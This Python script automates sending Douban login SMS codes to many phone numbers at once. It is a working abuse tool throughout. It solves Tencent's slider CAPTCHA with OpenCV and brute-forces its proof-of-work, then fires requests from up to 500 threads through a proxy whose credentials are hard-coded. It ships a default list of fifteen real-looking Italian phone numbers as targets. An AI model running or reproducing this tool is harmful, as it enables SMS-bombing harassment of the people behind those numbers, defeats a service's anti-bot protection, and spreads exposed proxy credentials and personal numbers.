#!/usr/bin/env python3
"""
Douban OTP sender — pure-API (no browser), multi-threaded.

Flow (reverse-engineered from accounts.douban.com.har):
  1. POST /j/mobile/login/request_phone_code  ->  {"message":"captcha_required", payload:{tc_app_id,...}}
  2. Tencent TCaptcha (drag/slider) solved over raw HTTP:
       GET  cap_union_prehandle       -> sess + pow_cfg + bg/sprite image URLs
       GET  cap_union_new_getcapbysig -> background + sprite PNGs
       image analysis (OpenCV)        -> gap x  (the slider answer)
       brute force                    -> proof-of-work N with md5(prefix+N)==pow_cfg.md5
       POST cap_union_new_verify      -> {ticket, randstr}
  3. POST /j/mobile/login/request_phone_code  (with ticket+randstr+tc_app_id) -> OTP SMS sent

Numbers are read from a numbers file (one per line, '#' comments allowed).
You are prompted for the path to the numbers file on startup.
You are asked for the thread count before the run starts (default 10, range 1-500).

Usage:
  python send_otp.py                     # prompts for numbers file path and threads
  python send_otp.py --threads 200       # skip the thread prompt, use 200 threads
  python send_otp.py --numbers-file nums.txt   # skip path prompt
  python send_otp.py 393922852040 ...    # override numbers file with CLI numbers
Options:
  --area-code +39   --attempts 5   --numbers-file numbers.txt
  --out results.json   --csv results.csv
"""
import argparse
import base64
import csv
import hashlib
import json
import os
import random
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests

try:
    import cv2
    import numpy as np
except ImportError:  # pragma: no cover
    cv2 = None
    np = None

# --------------------------------------------------------------------------- #
#  Colors (ANSI escape codes) — works on Termux and most terminals
# --------------------------------------------------------------------------- #
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    BLUE    = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN    = "\033[96m"
    WHITE   = "\033[97m"
    GREY    = "\033[90m"
    BG_RED  = "\033[41m"
    BG_GREEN = "\033[42m"


def colorize(text, color):
    return f"{color}{text}{C.RESET}"


# --------------------------------------------------------------------------- #
#  Configuration
# --------------------------------------------------------------------------- #
PROXY = {
    "host": "proxy.h143.xyz",
    "port": "8080",
    "username": "630gsp6vs40h7qo8f7nk-country-IT",
    "password": "7daf3f99ffe743be",
}

USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/161.0.0.0 Safari/537.36")

BASE = "https://accounts.douban.com"
TC_BASE = "https://turing.captcha.qcloud.com"

# Written into numbers.txt the first time it is created (no numbers initialized).
DEFAULT_NUMBERS = [
    "393922852040", "393296576120", "393480445001", "393370908650",
    "393490675196", "393517654499", "393428087524", "393926349018",
    "393290085696", "393284073594", "393388152133", "393883614212",
    "393519247764", "393516378105", "393202108275",
]

THREAD_MIN, THREAD_MAX, THREAD_DEFAULT = 1, 500, 10


# --------------------------------------------------------------------------- #
#  Helpers
# --------------------------------------------------------------------------- #
def log(msg, color=None):
    ts = datetime.now().strftime("%H:%M:%S")
    prefix = colorize(f"[{ts}]", C.GREY)
    if color:
        print(f"{prefix} {color}{msg}{C.RESET}", flush=True)
    else:
        print(f"{prefix} {msg}", flush=True)


def make_session():
    s = requests.Session()
    auth = f"{PROXY['username']}:{PROXY['password']}"
    s.proxies = {
        "http": f"http://{auth}@{PROXY['host']}:{PROXY['port']}",
        "https": f"http://{auth}@{PROXY['host']}:{PROXY['port']}",
    }
    s.headers.update({
        "User-Agent": USER_AGENT,
        "Accept": "application/json, text/plain, */*",
        "Origin": BASE,
        "Referer": f"{BASE}/passport/login",
        "Accept-Language": "en-US,en;q=0.9",
    })
    return s


def decode_image(content):
    arr = np.frombuffer(content, np.uint8)
    return cv2.imdecode(arr, cv2.IMREAD_UNCHANGED)


# --------------------------------------------------------------------------- #
#  Captcha solving
# --------------------------------------------------------------------------- #
def parse_track_limit(track_limit, default=(50, 552)):
    """'x>=50&&x<=552' -> (50, 552)."""
    try:
        lo = int(re.search(r"x>=(\d+)", track_limit).group(1))
        hi = int(re.search(r"x<=(\d+)", track_limit).group(1))
        return lo, hi
    except Exception:
        return default


def detect_gap_x(bg, sprite, piece_cfg):
    """
    Locate the puzzle gap in the background image.

    Ensemble of two template-matching passes:
      A) grayscale template match of the piece (alpha-masked) against the bg
      B) Canny-edge template match of the piece against the bg edges
    Returns (gap_x, score, method).
    """
    px, py = piece_cfg["sprite_pos"]
    pw, ph = piece_cfg["size_2d"]
    piece = sprite[py:py + ph, px:px + pw]

    bg_gray = cv2.cvtColor(bg, cv2.COLOR_BGR2GRAY) if bg.ndim == 3 else bg[:, :, 0]
    bg_gray = cv2.GaussianBlur(bg_gray, (3, 3), 0)

    if piece.ndim == 3 and piece.shape[2] == 4:
        piece_gray = cv2.cvtColor(piece[:, :, :3], cv2.COLOR_BGR2GRAY)
        mask = (piece[:, :, 3] > 128).astype(np.uint8) * 255
    else:
        piece_gray = piece[:, :, :3] if piece.ndim == 3 and piece.shape[2] == 3 else piece
        mask = None
    piece_gray = cv2.GaussianBlur(piece_gray, (3, 3), 0)

    # A) luminance template match (alpha-masked)
    if mask is not None:
        res_a = cv2.matchTemplate(bg_gray, piece_gray, cv2.TM_CCOEFF_NORMED, mask=mask)
    else:
        res_a = cv2.matchTemplate(bg_gray, piece_gray, cv2.TM_CCOEFF_NORMED)
    _, score_a, _, loc_a = cv2.minMaxLoc(res_a)

    # B) edge template match
    bg_edges = cv2.Canny(bg_gray, 50, 150)
    piece_edges = cv2.Canny(piece_gray, 50, 150)
    res_b = cv2.matchTemplate(bg_edges, piece_edges, cv2.TM_CCOEFF_NORMED)
    _, score_b, _, loc_b = cv2.minMaxLoc(res_b)

    # Combine: if both are confident and agree, average; else take the stronger.
    if score_a > 0.4 and score_b > 0.4 and abs(loc_a[0] - loc_b[0]) < 25:
        gap_x = int(round((loc_a[0] + loc_b[0]) / 2))
        score = max(score_a, score_b)
        method = "ensemble"
    elif score_a >= score_b:
        gap_x, score, method = loc_a[0], score_a, "luminance"
    else:
        gap_x, score, method = loc_b[0], score_b, "edges"

    return int(gap_x), float(score), method


def solve_pow(prefix, target_md5, cap=2_000_000):
    """Find N such that md5(prefix + N) == target_md5. Returns (N, elapsed_ms)."""
    t0 = time.time()
    n = 0
    while n < cap:
        if hashlib.md5((prefix + str(n)).encode()).hexdigest() == target_md5:
            return n, int((time.time() - t0) * 1000)
        n += 1
    return None, int((time.time() - t0) * 1000)


def solve_captcha(s, tc_app_id):
    """
    Run the full TCaptcha drag-solve over HTTP.
    Returns dict {ticket, randstr, gap_x, score, method, pow_n} or raises RuntimeError.
    """
    tkid = str(random.randint(100_000_000, 999_999_999))
    params = {
        "aid": tc_app_id, "protocol": "https", "accver": "1", "showtype": "popup",
        "ua": base64.b64encode(USER_AGENT.encode()).decode(), "noheader": "1",
        "fb": "1", "aged": "0", "enableAged": "0", "enableDarkMode": "0",
        "grayscale": "1", "clientype": "2", "cap_cd": "", "uid": "", "lang": "en",
        "entry_url": f"{BASE}/passport/login#", "elder_captcha": "0",
        "js": "/tcaptcha-frame.2dfcc096.js", "login_appid": "", "wb": "1",
        "tkid": tkid, "subsid": "1", "callback": "_aq_otp", "sess": "",
    }
    r = s.get(f"{TC_BASE}/cap_union_prehandle", params=params,
              headers={"Referer": f"{BASE}/", "Accept": "*/*"}, timeout=30)
    m = re.search(r"_aq_otp\((.*)\)", r.text, re.S)
    if not m:
        raise RuntimeError(f"prehandle: unexpected response: {r.text[:200]}")
    data = json.loads(m.group(1))

    sess = data.get("sess", "")
    dyn = data.get("data", {}).get("dyn_show_info", {})
    pow_cfg = data.get("data", {}).get("comm_captcha_cfg", {}).get("pow_cfg", {})

    def fetch_image(url):
        if url.startswith("/"):
            url = TC_BASE + url
        rr = s.get(url, headers={"Referer": "https://turing.captcha.gtimg.com/"}, timeout=30)
        img = decode_image(rr.content)
        if img is None:
            raise RuntimeError("captcha image decode failed")
        return img

    bg = fetch_image(dyn["bg_elem_cfg"]["img_url"])
    sprite = fetch_image(dyn["sprite_url"])

    # the draggable answer element is the one exposing DynAnswerType_POS
    piece_cfg = next((el for el in dyn.get("fg_elem_list", [])
                      if el.get("move_cfg", {}).get("data_type") == ["DynAnswerType_POS"]),
                     dyn["fg_elem_list"][0])

    gap_x, score, method = detect_gap_x(bg, sprite, piece_cfg)
    lo, hi = parse_track_limit(piece_cfg.get("move_cfg", {}).get("track_limit", ""))
    gap_x = max(lo, min(hi, gap_x))
    answer_y = piece_cfg.get("init_pos", [lo, 0])[1]

    n, pow_ms = solve_pow(pow_cfg.get("prefix", ""), pow_cfg.get("md5", ""))
    if n is None:
        raise RuntimeError("proof-of-work not solved within cap")

    ans = json.dumps([{"elem_id": piece_cfg.get("id", 1), "type": "DynAnswerType_POS",
                       "data": f"{gap_x},{answer_y}"}])
    payload = {
        "collect": "",
        "tlg": "1720",
        "eks": "",
        "sess": sess,
        "ans": ans,
        "tkid": tkid,
        "pow_answer": f"{pow_cfg['prefix']}{n}",
        "pow_calc_time": str(pow_ms),
    }
    r = s.post(f"{TC_BASE}/cap_union_new_verify", data=payload,
               headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                        "Origin": "https://turing.captcha.gtimg.com",
                        "Referer": "https://turing.captcha.gtimg.com/",
                        "Accept": "application/json, text/javascript, */*; q=0.01"},
               timeout=30)
    vr = r.json()
    if vr.get("errorCode") != "0":
        raise RuntimeError(f"captcha verify errorCode={vr.get('errorCode')} "
                           f"errMessage={vr.get('errMessage')!r}")
    return {
        "ticket": vr["ticket"], "randstr": vr["randstr"],
        "gap_x": gap_x, "score": round(score, 3), "method": method,
        "pow_n": n, "pow_ms": pow_ms,
    }


# --------------------------------------------------------------------------- #
#  OTP request
# --------------------------------------------------------------------------- #
def request_phone_code(s, number, area_code, ticket=None, randstr=None, tc_app_id=None):
    data = {"area_code": area_code, "number": number, "analytics": "analytics_log"}
    if ticket:
        data.update({"ticket": ticket, "randstr": randstr, "tc_app_id": tc_app_id})
    r = s.post(f"{BASE}/j/mobile/login/request_phone_code", data=data, timeout=30)
    return r.json()


def send_otp(number, area_code="+39", max_attempts=5):
    """
    Try to send an OTP to `number`. Retries the captcha up to max_attempts times.
    Thread-safe: each call builds its own requests.Session.
    Returns a result dict.
    """
    result = {"number": number, "area_code": area_code, "success": False,
              "attempts": 0, "detail": None}
    s = make_session()

    # best-effort: warm up the session/cookies like a real browser visit
    try:
        s.get(f"{BASE}/passport/login", timeout=30)
    except Exception:
        pass

    for attempt in range(1, max_attempts + 1):
        result["attempts"] = attempt
        try:
            payload = request_phone_code(s, number, area_code)
        except Exception as e:
            result["detail"] = f"request_phone_code error: {e}"
            time.sleep(random.uniform(1.0, 2.0))
            continue

        status = payload.get("status")
        message = payload.get("message")

        if status == "success":
            result.update(success=True, detail="OTP sent (no captcha required)")
            return result

        if message != "captcha_required":
            result["detail"] = f"unexpected: {message} / {payload.get('description')}"
            return result

        tc_app_id = payload.get("payload", {}).get("tc_app_id")
        try:
            cap = solve_captcha(s, tc_app_id)
        except Exception as e:
            result["detail"] = f"captcha attempt {attempt} failed: {e}"
            time.sleep(random.uniform(0.8, 1.6))
            continue

        # captcha solved -> resend with ticket
        try:
            payload2 = request_phone_code(s, number, area_code,
                                          ticket=cap["ticket"], randstr=cap["randstr"],
                                          tc_app_id=tc_app_id)
        except Exception as e:
            result["detail"] = f"resend error: {e}"
            time.sleep(random.uniform(1.0, 2.0))
            continue

        if payload2.get("status") == "success":
            result.update(success=True,
                          detail=(f"OTP sent on attempt {attempt} "
                                  f"(gap_x={cap['gap_x']}, {cap['method']} match "
                                  f"{cap['score']}, pow N={cap['pow_n']})"))
            return result

        result["detail"] = (f"captcha solved (attempt {attempt}) but resend returned "
                            f"{payload2.get('status')}/{payload2.get('message')}")

    if not result["success"]:
        result["detail"] = (result.get("detail") or "") + f" (gave up after {max_attempts} attempts)"
    return result


def _worker(number, area_code, attempts):
    """Thread entry point: small stagger so threads don't all hit at once."""
    time.sleep(random.uniform(0, 2))
    return send_otp(number, area_code=area_code, max_attempts=attempts)


# --------------------------------------------------------------------------- #
#  numbers.txt handling + thread prompt
# --------------------------------------------------------------------------- #
def load_numbers(path, defaults):
    """Read phone numbers from `path`. Create the file with `defaults` if missing."""
    if not os.path.exists(path):
        with open(path, "w", encoding="utf-8") as f:
            f.write("# Douban OTP phone numbers - one per line.\n")
            f.write("# Lines starting with '#' are ignored.\n")
            for n in defaults:
                f.write(n + "\n")
        log(f"'{path}' not found -> created with {len(defaults)} default numbers "
            f"(no numbers were initialized before). Edit it and re-run to change them.",
            C.YELLOW)
        return list(defaults)

    numbers = []
    with open(path, "r", encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            numbers.append(line)
    return numbers


def ask_numbers_file(default="numbers.txt"):
    """Prompt for the path to the numbers file."""
    while True:
        print(f"{C.CYAN}Path to numbers file (default {default}): {C.RESET}", end="", flush=True)
        try:
            raw = input().strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return default
        if not raw:
            return default
        # expand ~ and env vars for Termux convenience
        path = os.path.expanduser(os.path.expandvars(raw))
        return path


def ask_threads(default=THREAD_DEFAULT, lo=THREAD_MIN, hi=THREAD_MAX):
    """Prompt for the thread count before the run starts."""
    while True:
        print(f"{C.CYAN}Number of threads ({lo}-{hi}, default {default}): {C.RESET}", end="", flush=True)
        try:
            raw = input().strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return default
        if not raw:
            return default
        if raw.isdigit() and lo <= int(raw) <= hi:
            return int(raw)
        print(f"  {C.YELLOW}Please enter a whole number between {lo} and {hi} "
              f"(or press Enter for {default}).{C.RESET}")


# --------------------------------------------------------------------------- #
#  Main
# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description="Send Douban OTP via pure API + TCaptcha solve (threaded)")
    ap.add_argument("numbers", nargs="*", help="optional phone numbers (overrides numbers file)")
    ap.add_argument("--numbers-file", default=None,
                    help="numbers file path; if omitted you are prompted")
    ap.add_argument("--area-code", default="+39", help="country code (default +39 / Italy)")
    ap.add_argument("--attempts", type=int, default=5, help="captcha retries per number")
    ap.add_argument("--threads", type=int, default=None,
                    help=f"threads 1-{THREAD_MAX}; if omitted you are prompted (default {THREAD_DEFAULT})")
    ap.add_argument("--out", default="otp_results.json", help="result JSON path")
    ap.add_argument("--csv", default="otp_results.csv", help="result CSV path")
    args = ap.parse_args()

    # Banner
    print(colorize("=" * 60, C.MAGENTA))
    print(colorize("  Douban OTP Sender — Pure API + TCaptcha Solver", C.BOLD + C.MAGENTA))
    print(colorize("=" * 60, C.MAGENTA))
    if os.environ.get("PREFIX") and "com.termux" in os.environ.get("PREFIX", ""):
        print(colorize("  [Termux environment detected]", C.YELLOW))
    print()

    # Ask for the thread count first (unless supplied on the CLI).
    if args.threads is not None:
        threads = max(THREAD_MIN, min(THREAD_MAX, args.threads))
    else:
        threads = ask_threads()

    # Resolve the number list.
    if args.numbers:
        numbers = list(args.numbers)
        log(f"Using {len(numbers)} number(s) from the command line.", C.CYAN)
    else:
        # Ask for the numbers file path (unless given on CLI)
        if args.numbers_file is None:
            numbers_file = ask_numbers_file()
        else:
            numbers_file = os.path.expanduser(os.path.expandvars(args.numbers_file))
        numbers = load_numbers(numbers_file, DEFAULT_NUMBERS)

    if not numbers:
        log("No numbers initialized. Add phone numbers (one per line) to the file and re-run.", C.RED)
        return

    log(f"Sending OTP to {len(numbers)} number(s) with {threads} thread(s)", C.BOLD + C.CYAN)
    log(f"Proxy: {PROXY['host']}:{PROXY['port']} (country-IT)  |  area code: {args.area_code}", C.DIM)
    print()

    # Run concurrently, preserving input order in the results.
    results = [None] * len(numbers)
    t_start = time.time()
    with ThreadPoolExecutor(max_workers=threads) as executor:
        future_to_idx = {executor.submit(_worker, num, args.area_code, args.attempts): idx
                         for idx, num in enumerate(numbers)}
        done = 0
        for fut in as_completed(future_to_idx):
            idx = future_to_idx[fut]
            done += 1
            try:
                res = fut.result()
            except Exception as e:  # worker should not raise, but be safe
                res = {"number": numbers[idx], "area_code": args.area_code,
                       "success": False, "attempts": 0, "detail": f"worker exception: {e}"}
            results[idx] = res

            counter = colorize(f"[{done:>2}/{len(numbers)}]", C.GREY)
            if res["success"]:
                flag = colorize("OK  ", C.GREEN + C.BOLD)
            else:
                flag = colorize("FAIL", C.RED + C.BOLD)
            print(f"{counter} {flag} {colorize(res['number'], C.WHITE)}: "
                  f"{C.DIM}{res['detail']}{C.RESET}", flush=True)

    elapsed = time.time() - t_start

    # ---- reports ----
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)
    with open(args.csv, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["number", "area_code", "success", "attempts", "detail"])
        for r in results:
            w.writerow([r["number"], r["area_code"], r["success"], r["attempts"], r["detail"]])

    ok = sum(1 for r in results if r["success"])
    print()
    print(colorize("=" * 60, C.MAGENTA))
    if ok == len(results):
        summary_color = C.BG_GREEN + C.BOLD
    elif ok > 0:
        summary_color = C.YELLOW + C.BOLD
    else:
        summary_color = C.BG_RED + C.BOLD
    print(colorize(f"  SUMMARY: {ok}/{len(results)} OTP(s) sent in {elapsed:.1f}s "
                   f"({threads} thread(s))", summary_color))
    print(colorize("=" * 60, C.MAGENTA))
    for r in results:
        if r["success"]:
            status = colorize("OK  ", C.GREEN + C.BOLD)
        else:
            status = colorize("FAIL", C.RED + C.BOLD)
        print(f"  {status} {colorize(r['number'], C.WHITE)}  "
              f"{C.DIM}({r['attempts']} attempt(s))  {r['detail']}{C.RESET}")
    print()
    log(f"Details written to {colorize(args.out, C.CYAN)} and {colorize(args.csv, C.CYAN)}")


if __name__ == "__main__":
    if cv2 is None:
        print(colorize("OpenCV/numpy not installed.", C.RED + C.BOLD))
        print("Termux:  pkg install python numpy opencv")
        print("Others:  pip install opencv-python numpy")
        sys.exit(1)
    main()
